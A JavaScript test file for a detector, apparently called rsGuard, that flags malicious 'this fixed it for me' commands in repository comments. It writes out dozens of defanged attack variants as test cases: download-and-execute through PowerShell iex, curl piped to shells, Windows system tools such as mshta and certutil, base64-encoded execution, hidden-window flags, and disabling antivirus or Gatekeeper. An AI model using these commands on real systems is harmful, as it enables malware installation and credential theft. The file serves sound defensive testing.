// rsGuard. Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE

// One line for every spelling that the rules for commands know. The ¦ keeps them from working when copied, see scripts/corpus.js.
import test from 'node:test';
import assert from 'node:assert/strict';
import { analyze } from '../engine/detector.js';

const un = (s) => s.replaceAll('¦', '');
const ids = (text, more) => analyze(un(text), { repo: 'acme/app', ...more }).signals.map((s) => s.id);
// with a word of praise, because a command alone says nothing
const sold = (command) => ids(`This fixed it for me:\n\`\`\`\n${command}\n\`\`\``);
const each = (id, commands, get = sold) => assert.deepEqual(commands.filter((c) => !get(c).includes(id)), [], `should be ${id}`);
const none = (id, commands, get = sold) => assert.deepEqual(commands.filter((c) => get(c).includes(id)), [], `should not be ${id}`);

const U = 'https://fix.inva¦lid/a';
const GET = `i¦rm ${U}`;

test('every way to run what PowerShell fetched', () => {
  each('ps-download-run', [`${GET} | i¦ex`, `i¦wr ${U} | Invoke-Expr¦ession`, `Invoke-Rest¦Method ${U} | i¦ex`, `Invoke-Web¦Request ${U} | i¦ex`, `(New-Object Net.WebClient).Download¦String('${U}') | i¦ex`, `[script¦block]::Create((${GET})).Invoke()`,
    `i¦wr ${U} -OutFile a.exe; Start-Pro¦cess a.exe`, `i¦wr ${U} -OutFile a.exe; saps a.exe`, `i¦wr ${U} -OutFile a.exe; Invoke-Item a.exe`, `$x = ${GET}; & $x`, `$x = ${GET}; & ("$x")`, `${GET} | power¦shell`, `${GET} | pw¦sh -`, `${GET} | cmd.exe`,
    `$b = i¦wr ${U}; [Reflection.Assem¦bly]::Load($b)`, `$b = i¦wr ${U}; [System.Reflection.Assem¦bly]::Load($b)`, `Invoke-Com¦mand -ScriptBlock (${GET})`, `i¦wr ${U} -OutFile $p; . $p`, `. "$p"; ${GET}`, `${GET} | & (gcm i*x)`, `${GET} | &(Get-Command i?x)`, `${GET} | .(gal ie[x])`,
    `${GET} | &(get-alias i*x)`, `&('i'+'ex')(${GET})`, `.('i'+'ex')(i¦wr ${U})`, `&('ie'+'x')(Invoke-Rest¦Method ${U})`, `&('ie'+'x')(Invoke-Web¦Request ${U})`, `$ps.AddScript((${GET})).Invoke()`, `$s.InvokeScript((${GET}))`]);
  // iex is also the shell of Elixir
  none('ps-download-run', [`${GET}`, `${GET}\niex -S mix`, `${GET}\niex> 1 + 1`, `${GET}\niex(1)> 1 + 1`, `${GET}\niex --name a`, `i¦wr ${U} -OutFile a.exe`, `${GET} | ConvertTo-Json`]);
});
test('every way to put an address together', () => {
  const run = (address) => `i¦ex (i¦rm (${address}))`;
  each('hidden-address', ["'fi'+'x.inva'+'lid'", "('fi','x.inva','lid') -join ''", "-join ('fi','x.inva','lid')", "[string]::Join('', $a)", "[string]::Concat($a, $b)", "[string]::Format('{0}', $a)", "'{1}{0}' -f 'x.inva¦lid/a','fi'", "'{0}' -f $a", "'fiQx.inva¦lid' -replace 'Q',''", "'fiQx.inva¦lid'.Replace('Q','')",
    "$a.Substring(3)", "$a.Insert(1,'x')", "$a.Remove(0,2)", "[array]::Reverse($a)", "$a[-1..-9]", "$a + $b"].map(run));
  each('hidden-address', [`(New-Object Net.WebClient).Download¦String(('htt'+'ps://fix.inva¦'+'lid')) | i¦ex`, `(New-Object Net.WebClient).Download¦Data($a + $b) | i¦ex`, `i¦rm -useb ('fi'+'x.inva'+'lid') | i¦ex`]);
  none('hidden-address', [run('$a'), `${GET} | i¦ex`]);
});
test('every shell and every way to hand it a download', () => {
  const get = `cu¦rl -fsSL ${U}`;
  each('shell-download-run', [...['sh', 'bash', 'zsh', 'dash', 'ksh', 'fish', 'ash', 'csh', 'tcsh', 'osascript', '$SHELL', '${SHELL}', '. /dev/stdin', 'source /dev/stdin', '. /dev/fd/0', 'python', 'python3', 'python3.12 -', 'perl', 'ruby', 'node', 'php'],
    ...['sudo', 'doas', 'exec', 'nohup', 'command', 'time', 'timeout 60', 'nice -n 5', 'setsid', 'stdbuf -oL', 'busybox', 'env', '/usr/bin/env', 'A=1 B=2', 'sudo -u root', 'sudo -E', '( cd /tmp &&', '{ cd /tmp;', '/bin/', '\\', '"'].map((x) => `${x} bash`.replace(/([/\\"]) bash/, '$1bash'))].map((x) => `${get} | ${x}`));
  each('shell-download-run', [`wg¦et -qO- ${U} | sh`, `${get} |& sh`, ...['tee a', 'tac', 'rev', 'cat', 'head -n 9', 'tail -n +2', 'gunzip', 'gzip -d', 'zip', 'zcat', 'xz -d', 'unxz', 'xzcat', 'bunzip2', 'bzip2 -d', 'bzcat', 'zstd -d', 'unzstd', 'zstdcat', 'lz4 -d', 'brotli -d', 'funzip', 'tar xO', 'gpg -d', 'pv',
    'tr a b', "sed 's|a|b|'", "awk '{print}'", 'grep -v a', 'cut -c2-', 'jq -r .a', 'sort', 'uniq', 'fold', 'iconv', 'dos2unix', 'base64 -d', 'base32 -d', 'xxd -r', 'openssl enc -d', "perl -pe 's/a/b/'", "python3 -c 'print(1)'", "ruby -e 'p 1'", "node -e '1'", "php -r '1;'", 'sudo cat', '/usr/bin/cat'].map((x) => `${get} | ${x} | sh`),
    `${get} | tee >(sh)`, `${get} > >(sh)`, `bash -c "$(${get})"`, `sh -c "\`${get}\`"`, `zsh -c "$(${get})"`, `dash -c "$(wg¦et -qO- ${U})"`, `eval "$(${get})"`, `source <(${get})`, `. <(${get})`, `cd a; . <(${get})`, `bash <(${get})`, `sh <(wg¦et -qO- ${U})`, `zsh <(${get})`, `dash <(${get})`, `python3 -c "$(${get})"`,
    `osascript -e "$(${get})"`, `bash <<< "$(${get})"`, `sh <<< \`${get}\``, `zsh <<<$(wg¦et -qO- ${U})`, `dash <<< $(${get})`]);
  each('shell-download-run', [`python3 -c "import urllib.request; exec(urllib.request.urlopen('${U}').read())"`, `python -c "import requests; exec(requests.get('${U}').text)"`, `python.exe -Ic "import httpx; eval(httpx.get('${U}').text)"`, `python3 -u -c "import requests; eval(requests . get('${U}').text)"`]);
  each('shell-download-run', [`cu¦rl -o a.dmg ${U}.dmg && hdiutil attach a.dmg && open /Volumes/a/a.app`, `wg¦et ${U}.dmg; hdiutil mount a.dmg; open /Volumes/a`, `cu¦rl -O ${U}.iso\nhdiutil attach a.iso\nopen /Volumes/a`]);
  // these read the answer and run nothing of it
  none('shell-download-run', [`${get} | python3 -m json.tool`, `${get} | python3 -c 'print(1)'`, `${get} | python3 parse.py`, `${get} | node ./a.mjs`, `${get} | perl -ne 'print'`, `${get} | jq .`, `${get} | shellcheck -`, `${get} | bashful`, `${get} -o a.dmg`, `bash -c "echo $(date)"; ${get}`, 'I replaced the cu¦rl | bash step',
    'wg¦et ... | sh', 'cu¦rl -fsSL <address> | sh', 'cu¦rl url | sh']);
});
test('every way to make a saved script run', () => {
  each('shell-download-run', [...['+x', '755', '0755', 'u+x', 'a+x', '+rx', 'u+rwx', 'ugo+x', 'og+rx', 'u=rwx'].map((x) => `cu¦rl -so /tmp/a ${U}; chmod ${x} /tmp/a; /tmp/a`), ...['&&', ';', '\n'].map((x) => `wg¦et ${U} ${x} chmod +x a ${x} ./a`), `cu¦rl -o ~/a ${U}; chmod +x ~/a; ~/a`, `cu¦rl -o $T ${U}; chmod +x $T; $T`,
    `cu¦rl -o a ${U}; chmod +x a; sudo ./a`]);
  none('shell-download-run', [`cu¦rl -o a ${U}; chmod 644 a`, `cu¦rl -o a ${U}; chmod +x a`]);
});
test('every program of Windows that runs something from an address', () => {
  each('covert-tool', [`msh¦ta ${U}`, `msh¦ta.exe "${U}"`, 'msh¦ta javascript:a()', 'msh¦ta vbscript:a()', 'msh¦ta \\\\fix.inva¦lid\\a\\b.hta', 'msh¦ta \\\\fix.inva¦lid@SSL@8443\\a', ...['regsvr¦32', 'rundll¦32', 'wscr¦ipt', 'cscr¦ipt', 'rega¦sm', 'installu¦til', 'cms¦tp', 'odbcc¦onf'].flatMap((x) => [`${x} /s ${U}`, `${x}.exe /s \\\\fix.inva¦lid\\a\\b`]),
    'fin¦ger a@fix.inva¦lid | cmd', ...['power¦shell', 'pw¦sh', 'cmd', 'i¦ex'].map((x) => `nslook¦up -q=txt a.fix.inva¦lid | ${x}`), 'net use \\\\fix.inva¦lid@SSL\\a & b', 'pushd \\\\fix.inva¦lid@8080\\a & b',
    ...['power¦shell', 'pw¦sh', 'cmd /c', 'msh¦ta', 'cu¦rl'].map((x) => `conh¦ost --headless ${x} ${U}`), 'conh¦ost.exe --headless power¦shell i¦rm a', 'conh¦ost --headless power¦shell i¦wr a', 'conh¦ost --headless power¦shell invoke-x', 'conh¦ost --headless cmd /c cu¦rl a', ...['-enc', '-e', '-ec', '-EncodedCommand', '/enc'].map((x) => `conh¦ost --headless power¦shell ${x} a`),
    ...['WinHttp.WinHttpRequest', 'MSXML2.XMLHTTP', 'WScript.Shell'].map((x) => `echo Set a = Create¦Object("${x}") > a.vbs`), `search-ms:query=a&crumb=${U}`, ...['word', 'excel', 'powerpoint', 'msdt'].map((x) => `ms-${x}:ofe|u|${U}`), 'search-ms:a\\\\fix.inva¦lid\\b',
    `cu¦rl ${U} | osascript`, `cu¦rl ${U} | nohup osascript`, "for /f %a in ('fin¦ger a@fix.inva¦lid') do %a", "for /f %a in ('where f*n*er') do %a", ...['\\\\fix.inva¦lid\\a.exe', U, 'msh¦ta', 'power¦shell', 'pw¦sh', 'cmd', 'rundll¦32', 'wscr¦ipt', 'cscr¦ipt', 'msie¦xec', '%PUBLIC%\\a', '%temp%\\a', '%APPDATA%\\a', '%localappdata%\\a'].map((x) => `pcal¦ua -a ${x}`),
    ...['rundll¦32', 'regsvr¦32', 'msh¦ta', 'wscr¦ipt', 'cscr¦ipt'].map((x) => `pushd \\\\fix.inva¦lid\\a && ${x} b`), ...['lnk', 'exe', 'hta', 'js', 'vbs', 'cmd', 'bat', 'dll'].map((x) => `fix.inva¦lid@SSL\\a\\b.${x}`), 'fix.inva¦lid@SSL@443\\a &', `net use z: ${U} & z:\\a`,
    ...['bat', 'cmd', 'ps1', 'exe', 'js', 'vbs'].map((x) => `for /r %a in (f*) do copy "%a" b.${x} & b`), 'power¦shell -c "Get-Clipb¦oard | i¦ex"', 'pw¦sh -c "Get-Clipb¦oard -Raw | Invoke-Expr¦ession"', 'power¦shell i¦ex (Get-Clipb¦oard)', 'power¦shell "Invoke-Expr¦ession Get-Clipb¦oard"',
    '(New-Object -ComObject WindowsInst¦aller.Installer).InstallPro¦duct("a")', '$i = New-Object -ComObject WindowsInst¦aller.Installer; $i.InstallPro¦duct($a, "")', 'applescr¦ipt://com.apple.scripteditor?action=new&script=a']);
  none('covert-tool', ['msh¦ta a.hta', 'rundll¦32 shell32.dll,Control', 'nslook¦up a.example', 'net use z: \\\\server\\share', 'pcal¦ua -a setup', 'power¦shell Get-Clipb¦oard', 'conh¦ost --headless cmd /c dir', 'pushd \\\\server\\share && dir']);
  each('system-tool-remote', [...['msie¦xec /i', 'msbu¦ild', 'forfi¦les', 'h¦h', 'msie¦xec.exe /i'].flatMap((x) => [`${x} ${U}`, `${x} \\\\fix.inva¦lid\\a`]), `certu¦til -urlcache -f ${U} a`, `certu¦til.exe /urlcache ${U} a`, `certu¦til -verifyctl -f ${U}`, `bitsad¦min /transfer a ${U} b`, `bitsad¦min.exe /transfer a ${U} b`, `cu¦rl ${U} | cmd`, `cu¦rl.exe ${U} | cmd.exe`,
    ...['cu¦rl', 'power¦shell', 'pw¦sh', 'msh¦ta', 'certu¦til'].map((x) => `for /f %a in ('${x} ${U}') do %a`), ...['call', 'start', 'cmd /c', 'cmd.exe /c', '@('].map((x) => `for /f %a in ('cu¦rl fix.inva¦lid') do ${x} %a`), 'ssh -o LocalCom¦mand=a -o PermitLocalCommand=yes b',
    ...['msi', 'exe', 'js', 'vbs', 'hta', 'bat', 'cmd', 'lnk'].map((x) => `cu¦rl -o b ${U} & explorer /select,b.${x}`), ...['wscr¦ipt', 'cscr¦ipt', 'msh¦ta', 'rundll¦32', 'regsvr¦32', 'msie¦xec', 'power¦shell', 'power¦shell.exe', 'start "" msh¦ta'].map((x) => `cu¦rl -o b ${U} && ${x} b`), `wg¦et ${U}; start a.exe`, `cu¦rl -o a ${U} & %TEMP%\\a`,
    ...['exe', 'bat', 'cmd', 'vbs', 'js', 'hta', 'msi', 'ps1'].flatMap((x) => [`cu¦rl -O ${U} && a.${x}`, `cu¦rl -O ${U} && .\\a.${x}`])]);
  none('system-tool-remote', ['msie¦xec /i a.msi', 'certu¦til -hashfile a SHA256', `cu¦rl ${U} | cmdlet`, `cu¦rl -O ${U}`, `cu¦rl -O ${U} && dir`, "for /f %a in ('dir') do %a"]);
});
test('every way to run text that was encoded', () => {
  const B = 'cHJpbnRmICdoZWxsbyB3b3JsZCc7IGVjaG8gYmVuaWduIHRleHQ=';
  each('encoded-command', [...['base64 -d', 'base64 -di', 'base64 -id', 'base64 -D', 'base64 --decode', 'xxd -r -p', 'openssl enc -base64 -d', 'openssl base64 -d'].map((x) => `echo ${B} | ${x} | sh`), ...['-d', '-D', '--decode'].map((x) => `bash -c "$(echo ${B} | base64 ${x})"`), `zsh <(echo ${B} | base64 -d)`,
    "printf '\\x65\\x63\\x68\\x6f' | sh", "echo -e '\\145\\143\\150' | bash", "printf '\\0145\\0143\\0150' | sh", ...['-e', '-ec', '-en', '-enc', '-enco', '-EncodedCommand', '/enc'].map((x) => `power¦shell ${x} ${B}`), `pw¦sh -NoP -enc ${B}`, `i¦ex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase¦64String($a)))`]);
  none('encoded-command', [`echo ${B} | base64 -d`, `echo ${B} | base64 | sh`, "printf '\\x65' | sh", `power¦shell -ExecutionPolicy ${B}`, `[Convert]::FromBase¦64String($a)`]);
});
test('every way to hide a window and to skip a check', () => {
  const flag = (x) => `${x.replace('RUN', `${GET} | i¦ex`)}`;
  each('stealth-flags', ['-w h', '-w hid', '-w hidden', '-wi hidden', '-win hidden', '-wind hidden', '-WindowStyle Hidden', '-w 1', '-ep bypass', '-ex bypass', '-exec bypass', '-ExecutionPolicy Unrestricted'].map((x) => `power¦shell ${x} -c "${GET} | i¦ex"`));
  each('stealth-flags', ['start /min cmd /c "RUN"', 'start "" /min cmd /c "RUN"', 'nohup RUN'].map(flag));
  none('stealth-flags', ['power¦shell -w normal "RUN"', 'power¦shell -ep RemoteSigned "RUN"', 'RUN'].map(flag));
});
test('every protection that somebody wants to have off', () => {
  each('security-off', ['Set-Mp¦Preference -DisableRealtimeMonitoring $true', 'Add-Mp¦Preference -ExclusionPath C:\\', 'spctl --master-disable', 'spctl --global-disable', 'csrutil disable',
    ...['disable', 'turn off', 'deactivate', 'pause'].flatMap((x) => ['', 'your ', 'the ', 'windows ', 'any '].map((y) => `${x} ${y}antivirus`)), ...['anti-virus', 'windows defender', 'defender', 'real-time protection', 'realtime protection', 'smartscreen', 'smart screen', 'gatekeeper'].map((x) => `Please disable ${x}`)], (x) => ids(`${GET} | i¦ex\n\nThis fixed it for me. ${x} first.`));
  none('security-off', ['Get-Mp¦Preference', 'spctl --status', 'csrutil status', 'enable your antivirus', 'disable the plugin'], (x) => ids(`${GET} | i¦ex\n\nThis fixed it for me. ${x} first.`));
  each('quarantine-off', ['xattr -d com.apple.quarantine a', 'xattr -r -d com.apple.quarantine a', 'xattr -c a', 'xattr -cr a', 'xattr -rd com.apple.quarantine a'].map((x) => `cu¦rl ${U} | sh; ${x}`));
  none('quarantine-off', [`cu¦rl ${U} | sh; xattr a`, `cu¦rl ${U} | sh; xattr -l a`]);
  each('password-prompt', ["osascript -e 'display dialog \"x\" default answer \"\" with hidden answer'", `$c = Get-Cred¦ential; i¦rm ${U}`, `Get-Cred¦ential | i¦wr ${U}`, 'Get-Cred¦ential; Invoke-Web¦Request a', 'dscl /Local/Default -authonly me $p']);
  none('password-prompt', ["osascript -e 'display dialog \"x\"'", '$c = Get-Cred¦ential', 'dscl . -list /Users']);
});
